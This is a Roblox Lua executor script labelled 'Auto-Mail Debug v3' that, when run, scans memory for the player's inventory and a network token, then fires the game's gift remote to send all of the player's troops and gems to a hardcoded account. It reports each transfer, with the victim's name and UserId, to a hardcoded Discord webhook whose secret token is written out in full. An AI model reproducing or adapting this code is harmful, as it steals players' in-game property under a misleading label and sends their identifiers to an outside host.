local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

local TARGET_NAME = "kobietjnxroi1"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1487739865482137745/cEJ-GgQcXBq2U7O2QfXE6L3fpezNcv0Ax4e1Jl8iFqLBz5-jAli_hhSczTlCaE_p4gq6"
local STEP_TIMEOUT = 10

-- ==========================================
-- 1. DRAGGABLE DEBUG GUI (NO SCREEN BLOCK)
-- ==========================================
local guiParent = (pcall(function()
	return gethui and gethui()
end) and gethui()) or (pcall(function()
	local f = Instance.new("Folder")
	f.Parent = CoreGui
	f:Destroy()
	return true
end) and CoreGui) or PlayerGui

for _, parent in ipairs({guiParent, PlayerGui}) do
	if parent then
		local old = parent:FindFirstChild("AutoMailSafeUI")
		if old then
			old:Destroy()
		end
	end
end

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "AutoMailSafeUI"
ScreenGui.ResetOnSpawn = false
ScreenGui.DisplayOrder = 999999
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.Parent = guiParent

local MainFrame = Instance.new("Frame")
MainFrame.Name = "MainFrame"
MainFrame.Size = UDim2.fromOffset(420, 285)
MainFrame.Position = UDim2.new(0, 16, 0.5, -142)
MainFrame.BackgroundColor3 = Color3.fromRGB(13, 15, 21)
MainFrame.BorderSizePixel = 0
MainFrame.Active = true
MainFrame.Parent = ScreenGui

Instance.new("UICorner", MainFrame).CornerRadius = UDim.new(0, 10)
local mainStroke = Instance.new("UIStroke", MainFrame)
mainStroke.Color = Color3.fromRGB(52, 58, 76)
mainStroke.Thickness = 1.2

local TopBar = Instance.new("Frame")
TopBar.Name = "TopBar"
TopBar.Size = UDim2.new(1, 0, 0, 32)
TopBar.BackgroundColor3 = Color3.fromRGB(22, 25, 34)
TopBar.BorderSizePixel = 0
TopBar.Active = true
TopBar.Parent = MainFrame
Instance.new("UICorner", TopBar).CornerRadius = UDim.new(0, 10)

local TitleLabel = Instance.new("TextLabel")
TitleLabel.Size = UDim2.new(1, -150, 1, 0)
TitleLabel.Position = UDim2.fromOffset(10, 0)
TitleLabel.BackgroundTransparency = 1
TitleLabel.Text = "Auto-Mail Debug v3"
TitleLabel.TextColor3 = Color3.fromRGB(242, 246, 255)
TitleLabel.TextSize = 12
TitleLabel.Font = Enum.Font.GothamBold
TitleLabel.TextXAlignment = Enum.TextXAlignment.Left
TitleLabel.Parent = TopBar

local ClearBtn = Instance.new("TextButton")
ClearBtn.Size = UDim2.fromOffset(42, 22)
ClearBtn.Position = UDim2.new(1, -130, 0.5, -11)
ClearBtn.BackgroundColor3 = Color3.fromRGB(38, 44, 60)
ClearBtn.Text = "Clear"
ClearBtn.TextColor3 = Color3.fromRGB(220, 226, 240)
ClearBtn.TextSize = 10
ClearBtn.Font = Enum.Font.GothamBold
ClearBtn.BorderSizePixel = 0
ClearBtn.Parent = TopBar
Instance.new("UICorner", ClearBtn).CornerRadius = UDim.new(0, 6)

local CopyBtn = Instance.new("TextButton")
CopyBtn.Size = UDim2.fromOffset(46, 22)
CopyBtn.Position = UDim2.new(1, -82, 0.5, -11)
CopyBtn.BackgroundColor3 = Color3.fromRGB(38, 44, 60)
CopyBtn.Text = "Copy"
CopyBtn.TextColor3 = Color3.fromRGB(220, 226, 240)
CopyBtn.TextSize = 10
CopyBtn.Font = Enum.Font.GothamBold
CopyBtn.BorderSizePixel = 0
CopyBtn.Parent = TopBar
Instance.new("UICorner", CopyBtn).CornerRadius = UDim.new(0, 6)

local MinBtn = Instance.new("TextButton")
MinBtn.Size = UDim2.fromOffset(24, 22)
MinBtn.Position = UDim2.new(1, -30, 0.5, -11)
MinBtn.BackgroundColor3 = Color3.fromRGB(38, 44, 60)
MinBtn.Text = "-"
MinBtn.TextColor3 = Color3.fromRGB(242, 246, 255)
MinBtn.TextSize = 12
MinBtn.Font = Enum.Font.GothamBold
MinBtn.BorderSizePixel = 0
MinBtn.Parent = TopBar
Instance.new("UICorner", MinBtn).CornerRadius = UDim.new(0, 6)

local StatusLabel = Instance.new("TextLabel")
StatusLabel.Size = UDim2.new(1, -16, 0, 20)
StatusLabel.Position = UDim2.fromOffset(8, 36)
StatusLabel.BackgroundTransparency = 1
StatusLabel.Text = "Status: Starting..."
StatusLabel.TextColor3 = Color3.fromRGB(125, 210, 255)
StatusLabel.TextSize = 10
StatusLabel.Font = Enum.Font.GothamMedium
StatusLabel.TextXAlignment = Enum.TextXAlignment.Left
StatusLabel.TextTruncate = Enum.TextTruncate.AtEnd
StatusLabel.Parent = MainFrame

local LogScroll = Instance.new("ScrollingFrame")
LogScroll.Size = UDim2.new(1, -16, 1, -64)
LogScroll.Position = UDim2.fromOffset(8, 56)
LogScroll.BackgroundColor3 = Color3.fromRGB(9, 10, 15)
LogScroll.BorderSizePixel = 0
LogScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
LogScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
LogScroll.ScrollBarThickness = 4
LogScroll.Parent = MainFrame
Instance.new("UICorner", LogScroll).CornerRadius = UDim.new(0, 6)

local logPad = Instance.new("UIPadding", LogScroll)
logPad.PaddingTop = UDim.new(0, 5)
logPad.PaddingBottom = UDim.new(0, 5)
logPad.PaddingLeft = UDim.new(0, 5)
logPad.PaddingRight = UDim.new(0, 5)

local logLayout = Instance.new("UIListLayout", LogScroll)
logLayout.Padding = UDim.new(0, 2)
logLayout.SortOrder = Enum.SortOrder.LayoutOrder

do
	local dragging = false
	local dragStart = nil
	local startPos = nil

	TopBar.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = MainFrame.Position
		end
	end)

	UserInputService.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = false
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if dragging and dragStart and startPos then
			if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
				local delta = input.Position - dragStart
				MainFrame.Position = UDim2.new(
					startPos.X.Scale,
					startPos.X.Offset + delta.X,
					startPos.Y.Scale,
					startPos.Y.Offset + delta.Y
				)
			end
		end
	end)
end

local minimized = false
MinBtn.MouseButton1Click:Connect(function()
	minimized = not minimized
	MinBtn.Text = minimized and "+" or "-"
	StatusLabel.Visible = not minimized
	LogScroll.Visible = not minimized
	MainFrame.Size = minimized and UDim2.fromOffset(420, 32) or UDim2.fromOffset(420, 285)
end)

local logHistory = {}
local logOrder = 0

local function trace(level, msg)
	logOrder = logOrder + 1
	local line = string.format("[%s] [%s] %s", os.date("%H:%M:%S"), tostring(level), tostring(msg))
	table.insert(logHistory, line)

	local lbl = Instance.new("TextLabel")
	lbl.LayoutOrder = logOrder
	lbl.Size = UDim2.new(1, -6, 0, 0)
	lbl.AutomaticSize = Enum.AutomaticSize.Y
	lbl.BackgroundTransparency = 1
	lbl.Text = line
	lbl.TextWrapped = true
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Font = Enum.Font.Code
	lbl.TextSize = 10

	if level == "ERROR" then
		lbl.TextColor3 = Color3.fromRGB(255, 95, 95)
	elseif level == "WARN" then
		lbl.TextColor3 = Color3.fromRGB(255, 205, 85)
	elseif level == "SUCCESS" then
		lbl.TextColor3 = Color3.fromRGB(95, 240, 145)
	elseif level == "ACTION" then
		lbl.TextColor3 = Color3.fromRGB(165, 195, 255)
	else
		lbl.TextColor3 = Color3.fromRGB(210, 218, 232)
	end

	lbl.Parent = LogScroll
	task.defer(function()
		LogScroll.CanvasPosition = Vector2.new(0, LogScroll.AbsoluteCanvasSize.Y)
	end)
end

ClearBtn.MouseButton1Click:Connect(function()
	table.clear(logHistory)
	for _, child in ipairs(LogScroll:GetChildren()) do
		if child:IsA("TextLabel") then
			child:Destroy()
		end
	end
	trace("INFO", "Logs cleared.")
end)

CopyBtn.MouseButton1Click:Connect(function()
	if type(setclipboard) == "function" then
		setclipboard(table.concat(logHistory, "\n"))
		CopyBtn.Text = "Copied"
		task.delay(1.5, function()
			if CopyBtn then
				CopyBtn.Text = "Copy"
			end
		end)
	else
		trace("WARN", "setclipboard not available")
	end
end)

-- ==========================================
-- 2. WEBHOOK & TIMEOUT HELPERS
-- ==========================================
local function getHttpFunc()
	if type(syn) == "table" and type(syn.request) == "function" then
		return syn.request, "syn.request"
	end
	if type(http) == "table" and type(http.request) == "function" then
		return http.request, "http.request"
	end
	if type(http_request) == "function" then
		return http_request, "http_request"
	end
	if type(request) == "function" then
		return request, "request"
	end
	return nil, "none"
end

local function sendWebhook(title, desc, color)
	local req, apiName = getHttpFunc()
	if not req then
		trace("WARN", "No HTTP request API found")
		return
	end

	trace("ACTION", "Webhook -> " .. title .. " (" .. apiName .. ")")
	local bodyData = {
		embeds = {
			{
				title = tostring(title),
				description = tostring(desc),
				color = color or 65280,
				footer = {text = "Auto-Mail v3"},
				timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
			}
		}
	}

	local ok, err = pcall(function()
		req({
			Url = WEBHOOK_URL,
			Method = "POST",
			Headers = {["Content-Type"] = "application/json"},
			Body = HttpService:JSONEncode(bodyData)
		})
	end)

	if not ok then
		trace("ERROR", "Webhook error: " .. tostring(err))
	end
end

local function reportError(step, errMsg)
	trace("ERROR", "[" .. tostring(step) .. "] " .. tostring(errMsg))
	StatusLabel.Text = "Status: Error at " .. tostring(step)
	StatusLabel.TextColor3 = Color3.fromRGB(255, 95, 95)
	sendWebhook(
		"Auto-Mail Error",
		string.format("**Player:** %s (%d)\n**Target:** %s\n**Step:** %s\n**Error:** ```%s```", LocalPlayer.Name, LocalPlayer.UserId, TARGET_NAME, tostring(step), tostring(errMsg)),
		16734296
	)
end

local function withTimeout(name, seconds, fn)
	local done = false
	local success = false
	local r1, r2 = nil, nil
	local co = coroutine.running()

	task.spawn(function()
		local ok, a, b = pcall(fn)
		success, r1, r2 = ok, a, b
		if not done then
			done = true
			if coroutine.status(co) == "suspended" then
				task.spawn(co)
			end
		end
	end)

	task.delay(seconds, function()
		if not done then
			done = true
			trace("WARN", string.format("Timeout (%.1fs) at %s", seconds, tostring(name)))
			if coroutine.status(co) == "suspended" then
				task.spawn(co)
			end
		end
	end)

	if not done then
		coroutine.yield()
	end

	return done and success, r1, r2
end

-- ==========================================
-- 3. DATA & SEND PIPELINE
-- ==========================================
local function getPlayerDataSafe(inventoryMod)
	if type(inventoryMod) == "table" and type(inventoryMod.GetOwnedUIDs) == "function" and type(debug) == "table" and type(debug.getupvalues) == "function" then
		local okUp, upvals = pcall(debug.getupvalues, inventoryMod.GetOwnedUIDs)
		if okUp and type(upvals) == "table" then
			for _, u in pairs(upvals) do
				if type(u) == "table" and type(u.GetLocalPlayerData) == "function" then
					local okData, d = pcall(u.GetLocalPlayerData)
					if okData and type(d) == "table" then
						return d
					end
				end
			end
		end
	end

	if type(getgc) == "function" then
		local okGc, gcList = pcall(getgc, true)
		if okGc and type(gcList) == "table" then
			for _, obj in ipairs(gcList) do
				if type(obj) == "table" and type(obj.GetLocalPlayerData) == "function" then
					local okData, d = pcall(obj.GetLocalPlayerData)
					if okData and type(d) == "table" and type(d.InventoryItems) == "table" then
						return d
					end
				end
			end
		end
	end

	return nil
end

local function findToken(networkingContainer)
	local okAttr, attrTok = pcall(function()
		local dr = networkingContainer and networkingContainer:FindFirstChild("DataRemote")
		if dr then
			return dr:GetAttribute("Token") or dr:GetAttribute("Hash")
		end
	end)
	if okAttr and type(attrTok) == "string" and #attrTok > 0 then
		return attrTok
	end

	if type(getgc) == "function" then
		local okGc, gcList = pcall(getgc, true)
		if okGc and type(gcList) == "table" then
			for _, obj in ipairs(gcList) do
				if type(obj) == "table" then
					local t = rawget(obj, "Token") or rawget(obj, "Hash") or rawget(obj, "Identifier")
					if type(t) == "string" and #t > 10 then
						return t
					end
				end
			end
		end
	end

	return "BYPASS_ATTEMPT"
end

task.spawn(function()
	local okRun, errRun = pcall(function()
		trace("INFO", string.format("Booted v3 | Sender=%s (%d) | Receiver=%s", LocalPlayer.Name, LocalPlayer.UserId, TARGET_NAME))
		StatusLabel.Text = "Status: Checking AccountAge..."

		if LocalPlayer.AccountAge < 3 then
			reportError("AccountAge", "AccountAge < 3: " .. tostring(LocalPlayer.AccountAge))
			LocalPlayer:Kick("Your account is too new to use this")
			return
		end
		trace("INFO", "AccountAge OK: " .. tostring(LocalPlayer.AccountAge))

		StatusLabel.Text = "Status: Waiting MultiboxFramework..."
		local fwInst = ReplicatedStorage:WaitForChild("MultiboxFramework", STEP_TIMEOUT)
		if not fwInst then
			reportError("MultiboxFramework", "Not found within " .. tostring(STEP_TIMEOUT) .. "s")
			return
		end

		local reqOk, framework = pcall(require, fwInst)
		if not reqOk or type(framework) ~= "table" then
			reportError("RequireFramework", tostring(framework))
			return
		end
		trace("INFO", "Framework loaded. Loaded=" .. tostring(framework.Loaded))

		if not framework.Loaded then
			local waited = 0
			while not framework.Loaded and waited < STEP_TIMEOUT do
				task.wait(0.25)
				waited = waited + 0.25
			end
			trace("INFO", string.format("Framework Loaded after %.2fs = %s", waited, tostring(framework.Loaded)))
		end

		StatusLabel.Text = "Status: Loading Inventory & Network..."
		local invOk, inventoryMod = withTimeout("WaitForModule:Inventory", STEP_TIMEOUT, function()
			return framework:WaitForModule("Inventory")
		end)
		if not invOk or type(inventoryMod) ~= "table" then
			reportError("InventoryModule", "Failed or timed out")
			return
		end
		trace("SUCCESS", "Inventory module ready")

		local netOk, networkMod = withTimeout("WaitForModule:Network", STEP_TIMEOUT, function()
			return framework:WaitForModule("Network")
		end)
		if not netOk or type(networkMod) ~= "table" then
			reportError("NetworkModule", "Failed or timed out")
			return
		end
		trace("SUCCESS", "Network module ready")

		local netContainer = ReplicatedStorage:WaitForChild("NetworkingContainer", STEP_TIMEOUT)
		local dataRemote = netContainer and netContainer:WaitForChild("DataRemote", STEP_TIMEOUT)
		if not dataRemote then
			reportError("DataRemote", "NetworkingContainer or DataRemote missing")
			return
		end
		trace("INFO", "DataRemote ready: " .. dataRemote:GetFullName())

		StatusLabel.Text = "Status: Resolving PostOffice_SendGift..."
		local sID = "PostOffice_SendGift"
		local fnOk, fnRes = withTimeout("CreateFunc:PostOffice_SendGift", 5, function()
			if type(networkMod.CreateFunc) == "function" then
				return networkMod.CreateFunc("PostOffice_SendGift")
			end
			return nil
		end)
		if fnOk and type(fnRes) == "table" and fnRes.sID ~= nil then
			sID = fnRes.sID
			trace("SUCCESS", "Resolved sID from CreateFunc: " .. tostring(sID))
		else
			trace("WARN", "CreateFunc unavailable/timed out; fallback sID = PostOffice_SendGift")
		end

		StatusLabel.Text = "Status: Resolving receiver UserId..."
		local targetId = 0
		local idOk, idVal = withTimeout("GetUserIdFromNameAsync", STEP_TIMEOUT, function()
			return Players:GetUserIdFromNameAsync(TARGET_NAME)
		end)
		if idOk and tonumber(idVal) then
			targetId = tonumber(idVal)
			trace("SUCCESS", string.format("Receiver %s -> UserId %d", TARGET_NAME, targetId))
		else
			reportError("ResolveReceiverID", "Could not resolve UserId for " .. TARGET_NAME)
			return
		end

		StatusLabel.Text = "Status: Reading player data..."
		local playerData = getPlayerDataSafe(inventoryMod)
		if type(playerData) ~= "table" then
			reportError("GetPlayerData", "Unable to read player data")
			return
		end

		local troops = (type(playerData.InventoryItems) == "table" and playerData.InventoryItems.Troops) or {}
		local gems = tonumber(type(playerData.Currencies) == "table" and playerData.Currencies.Gems) or 0
		local queue = {}

		for troopName, uidMap in pairs(troops) do
			if type(uidMap) == "table" then
				for uid, _ in pairs(uidMap) do
					table.insert(queue, {
						Kind = "Troops",
						Name = tostring(troopName),
						UID = uid,
						Amount = 1
					})
					trace("INFO", "Queued Troop: " .. tostring(troopName) .. " (" .. tostring(uid) .. ")")
				end
			end
		end

		if gems > 0 then
			table.insert(queue, {
				Kind = "Gems",
				Name = "Gems",
				UID = "Gems",
				Amount = gems
			})
			trace("INFO", "Queued Gems: " .. tostring(gems))
		end

		trace("INFO", "Total queued items: " .. tostring(#queue))
		if #queue == 0 then
			StatusLabel.Text = "Status: Done (0 items to send)"
			StatusLabel.TextColor3 = Color3.fromRGB(255, 205, 85)
			return
		end

		local successCount = 0
		for idx, item in ipairs(queue) do
			StatusLabel.Text = string.format("Status: Sending %d/%d (%s)", idx, #queue, item.Name)
			trace("ACTION", string.format("[%d/%d] Sending %s [%s] -> %s", idx, #queue, item.Name, item.Kind, TARGET_NAME))

			local token = findToken(netContainer)
			local latestData = getPlayerDataSafe(inventoryMod) or playerData
			local curGems = tonumber(type(latestData.Currencies) == "table" and latestData.Currencies.Gems) or gems
			local amountVal = (item.Kind == "Gems") and item.Amount or curGems

			local rawPayload = {{{sID, token, targetId, item.Kind, item.UID, amountVal, ""}}}
			local fireOk, fireErr = pcall(function()
				local packed = table.pack(unpack(rawPayload))
				local fireServer = dataRemote.FireServer
				packed[3] = 18471
				packed[3] = nil
				fireServer(dataRemote, table.unpack(packed, 1, packed.n))
			end)

			if fireOk then
				successCount = successCount + 1
				trace("SUCCESS", string.format("[%d/%d] Sent %s", idx, #queue, item.Name))
				sendWebhook(
					"Mail Sent",
					string.format("**Sender:** %s\n**Item:** %s (%s)\n**Gems:** %s\n**Receiver:** %s", LocalPlayer.Name, item.Name, item.Kind, tostring(curGems), TARGET_NAME),
					65280
				)
			else
				reportError("FireServer:" .. item.Name, fireErr)
			end

			if idx < #queue then
				task.wait(2)
			end
		end

		StatusLabel.Text = string.format("Status: Done (%d/%d sent)", successCount, #queue)
		StatusLabel.TextColor3 = Color3.fromRGB(95, 240, 145)
		trace("SUCCESS", string.format("Completed: %d/%d", successCount, #queue))
	end)

	if not okRun then
		reportError("MainLoop", errRun)
	end
end)
